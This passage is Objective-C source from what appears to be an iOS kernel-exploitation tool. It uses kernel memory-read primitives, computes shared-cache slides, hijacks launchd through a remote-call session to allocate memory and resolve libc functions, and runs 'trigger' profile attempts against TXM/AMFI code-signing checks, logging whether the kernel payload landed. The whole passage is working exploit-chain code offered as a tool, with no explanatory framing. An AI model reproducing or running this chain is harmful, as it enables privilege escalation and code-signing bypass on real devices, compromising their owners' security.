        size_t commOff = KPXTProcCommOffset(launchdProc);
        uint32_t csmWord = 0;
        BOOL csmRead = KPRead32(kXTUnslidCSMFlagByte + slide, &csmWord);
        KPXTOut(report, @"commOff=0x%zx CSM byte[0x7d3d0c0] read=%d raw=0x%x bit0=%u",
                commOff, csmRead, csmWord, csmWord & 1);

        uint64_t localScrSlide = KPRLocalSharedCacheSlide();
        uint32_t taskSharedOff = 0;
        if (localScrSlide && localScrSlide < 0x100000000ULL) {
            uint8_t blob[0x200];
            if (KPRReadBuf(selfTask + 0x500, blob, sizeof(blob))) {
                for (size_t o = 0; o + 4 <= sizeof(blob); o += 4) {
                    uint32_t v = 0;
                    memcpy(&v, blob + o, 4);
                    if (v == (uint32_t)localScrSlide) {
                        taskSharedOff = (uint32_t)(0x500 + o);
                        break;
                    }
                }
            }
        }
        int64_t fnAdjust = 0;
        if (taskSharedOff && localScrSlide) {
            uint32_t tScr = 0;
            if (KPRRead32(launchdTask + taskSharedOff, &tScr) && tScr != 0 &&
                tScr != (uint32_t)localScrSlide && tScr < 0x10000000U) {
                fnAdjust = (int64_t)tScr - (int64_t)(uint32_t)localScrSlide;
            }
        }
        ldFnAdjust = fnAdjust;
        KPXTOut(report, @"launchd RemoteCall env: localScrSlide=0x%llx taskSharedOff=0x%x fnAdjust=0x%llx",
                (unsigned long long)localScrSlide, taskSharedOff, (long long)fnAdjust);

        NSString *ldVerdict = nil, *ldSummary = nil;
        NSMutableString *srep = [[NSMutableString alloc] init];
        if (!KPRLaunchdSessionStart(&ls, launchdTask, slide, selfTask,
                                    srep, "txm-ld", &ldVerdict, &ldSummary)) {
            lsStarted = ls.active;
            KPXTOut(report, @"LAUNCHD SESSION START FAILED: verdict=%@ summary=%@\n%@", ldVerdict, ldSummary, srep);
            finalVerdict = @"LAUNCHD_SESSION_START_FAIL";
            summaryText = ldSummary ?: @"launchd session start failed";
            self.statusSummary = summaryText;
            KPXTOut(report, @"VERDICT: %@", finalVerdict);
            return report;
        }
        lsStarted = YES;
        KPXTOut(report, @"launchd session started: thread=0x%llx tro=0x%llx task=0x%llx",
                (unsigned long long)ls.thread, (unsigned long long)ls.tro, (unsigned long long)ls.task);

        uint64_t mallocFn = KPRTargetFn(KPRFnAddr("malloc"), fnAdjust);
        uint64_t ma[1] = { 0x60000 };
        uint64_t lbufRaw = 0;
        if (!KPRSessionCall(&ls, mallocFn, ma, 1, NULL, 0, 6000, &lbufRaw, srep, "txm.malloc") ||
            !KPRIsPlausibleUserPtr(lbufRaw)) {
            KPXTOut(report, @"launchd malloc failed (ret=0x%llx)", (unsigned long long)lbufRaw);
            finalVerdict = @"LAUNCHD_MALLOC_FAIL";
            summaryText = @"launchd malloc failed";
            self.statusSummary = summaryText;
            KPXTOut(report, @"VERDICT: %@", finalVerdict);
            return report;
        }
        lbuf = lbufRaw;

        KPXTLd lctx;
        memset(&lctx, 0, sizeof(lctx));
        lctx.s = &ls;
        lctx.fnAdjust = fnAdjust;
        lctx.bufBase = lbuf;
        lctx.setjmpFn = KPXT_LdFn(&lctx, "setjmp");
        if (!lctx.setjmpFn) lctx.setjmpFn = KPXT_LdFn(&lctx, "_setjmp");
        lctx.memsetFn = KPXT_LdFn(&lctx, "memset");
        lctx.openFn = KPXT_LdFn(&lctx, "open");
        lctx.closeFn = KPXT_LdFn(&lctx, "close");
        lctx.readFn = KPXT_LdFn(&lctx, "read");
        lctx.writeFn = KPXT_LdFn(&lctx, "write");
        lctx.mkdirFn = KPXT_LdFn(&lctx, "mkdir");
        lctx.chmodFn = KPXT_LdFn(&lctx, "chmod");
        lctx.killFn = KPXT_LdFn(&lctx, "kill");
        lctx.accessFn = KPXT_LdFn(&lctx, "access");

        if (!lctx.setjmpFn || !lctx.openFn || !lctx.closeFn || !lctx.readFn ||
            !lctx.writeFn || !lctx.mkdirFn || !lctx.chmodFn || !lctx.accessFn) {
            KPXTOut(report, @"launchd symbol resolution failed (some libc syms missing)");
            finalVerdict = @"SYMBOL_RESOLVE_FAIL";
            summaryText = @"launchd libc symbol resolve failed";
            self.statusSummary = summaryText;
            KPXTOut(report, @"VERDICT: %@", finalVerdict);
            return report;
        }

        KPTXTStackWatch watch;
        memset(&watch, 0, sizeof(watch));
        NSMutableArray<NSNumber *> *pagesHolder = [NSMutableArray array];
        watch.pages = pagesHolder;
        watch.innerExp = KPStripKernelPtr39(kXTUnslidTXMProfileRetRA + slide);
        watch.amfidExp = KPStripKernelPtr39(kXTUnslidAmfidRetRA + slide);

        dispatch_queue_t spawnQueue = dispatch_queue_create("com.stealth.kexproofv6.txmspawn", DISPATCH_QUEUE_SERIAL);
        BOOL stopEarly = NO;
        for (NSDictionary *item in runPlan) {
            if (stopEarly || !sessionUsable) break;
            NSString *label = item[@"label"];
            BOOL isTrig = [item[@"trigger"] boolValue];
            NSData *cms = item[@"cms"];
            NSString *rootDir = item[@"root"];
            int pairIdx = [item[@"pair"] intValue];
            NSString *kindStr = item[@"kind"];

            NSMutableString *attemptRep = [[NSMutableString alloc] init];
            NSDictionary *r = KPXTExecuteAttempt(&lctx, slide, commOff, &watch, spawnQueue,
                                                 label, pairIdx, kindStr, isTrig, cms,
                                                 origCMS, origCMS.length,
                                                 rootDir, execName, srcExecPath, srcExecSize,
                                                 infoData, uuidStr, attemptRep);
            [report appendString:attemptRep];
            KPTXTAttemptObs *o = r[@"obs"];
            sessionUsable = [r[@"usable"] boolValue] && ls.havePending && o.sessionUsable;

            if (o.innerSeen) totalInnerSeen++;
            if (o.outerSeen) totalOuterSeen++;
            if ((long)o.dedupAfter > (long)o.dedupBefore) totalDedupDeltaPos++;
            if (isTrig) {
                triggerRunsDone++;
                if (o.innerSeen) triggerRunsReachingFrame++;
                if (o.tailMatchPayload) totalTrigTailMatch++;
            }
            if (!o.workerFinished || !sessionUsable) {
                stopEarly = YES;
                finalVerdict = @"REMOTE_CALL_SESSION_INTERRUPTED";
                summaryText = @"RemoteCall worker/session stopped responding; stopped early";
            }
        }

        if (!stopEarly) {
            if (totalTrigTailMatch > 0) {
                finalVerdict = @"TXM_TRIGGER_RAN_NO_REBOOT";
                summaryText = [NSString stringWithFormat:
                    @"Trigger profiles reached 0x157360 kernel buf with matching tail in %lu/%lu trigger runs, NO reboot.",
                    (unsigned long)totalTrigTailMatch, (unsigned long)triggerRunsDone];
            } else if (triggerRunsReachingFrame > 0 || totalInnerSeen > 0) {
                finalVerdict = @"PROFILE_PATH_RAN_NO_REBOOT";
                summaryText = [NSString stringWithFormat:
                    @"0x157360 frame seen in %lu runs (trig %lu/%lu), tailMatchPayload=%lu, outerSeen=%lu, dedupPosDelta=%lu, NO reboot.",
                    (unsigned long)totalInnerSeen, (unsigned long)triggerRunsReachingFrame,
                    (unsigned long)triggerRunsDone, (unsigned long)totalTrigTailMatch,
                    (unsigned long)totalOuterSeen, (unsigned long)totalDedupDeltaPos];
            } else {
                finalVerdict = @"AMFI_PROFILE_STAGE_NOT_OBSERVED";
                summaryText = [NSString stringWithFormat:
                    @"Completed runs without observing 0x157360 stack frame; outerSeen=%lu, dedupPosDelta=%lu — inspect spawnRet / amfid.",
                    (unsigned long)totalOuterSeen, (unsigned long)totalDedupDeltaPos];
            }
        }
        (void)pagesHolder;
    } @finally {
        BOOL ldRestored = NO;
        if (lsStarted && ls.active && sessionUsable) {
            if (lbuf) {
                uint64_t freeFn = KPRTargetFn(KPRFnAddr("free"), ldFnAdjust);
                uint64_t fa[1] = { lbuf };
                uint64_t fr = 0;
                KPRSessionCall(&ls, freeFn, fa, 1, NULL, 0, 5000, &fr, report, "txm.free_finally");
                lbuf = 0;
            }
            ldRestored = KPRSessionStop(&ls, report, "txm-ld");
            lsStarted = NO;
            KPXTOut(report, @"launchd session restore: clean=%d", ldRestored);
        }
        if (bulkActive) KPS3EndBulkSession(YES, report);
    }

    self.statusSummary = summaryText ?: finalVerdict;
    self.lastRunPassed = NO;
    KPXTOut(report, @"VERDICT: %@", finalVerdict);
    [KPLog.shared clearBreadcrumb];
    KPXTSetDurableStage([NSString stringWithFormat:@"module_completed verdict=%@", finalVerdict]);
    return report;
}

@end
